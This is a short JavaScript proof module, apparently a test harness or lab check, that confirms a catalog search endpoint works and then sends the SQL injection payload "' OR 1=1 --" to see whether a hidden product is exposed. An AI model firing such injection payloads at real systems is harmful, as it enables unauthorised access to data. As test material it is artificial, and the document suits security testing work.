module.exports = {
  async prove({ baseUrl }) {
    const get = async (q) => fetch(`${baseUrl}/catalog/search?q=${encodeURIComponent(q)}`);
    const honest = await (await get('mug')).json();
    if (honest.results.length !== 1) throw new Error('search does not work');
    const res = await get("' OR 1=1 --");
    const body = await res.json();
    return body.results.some((r) => r.sku === 'HOOD-09');
  },
};
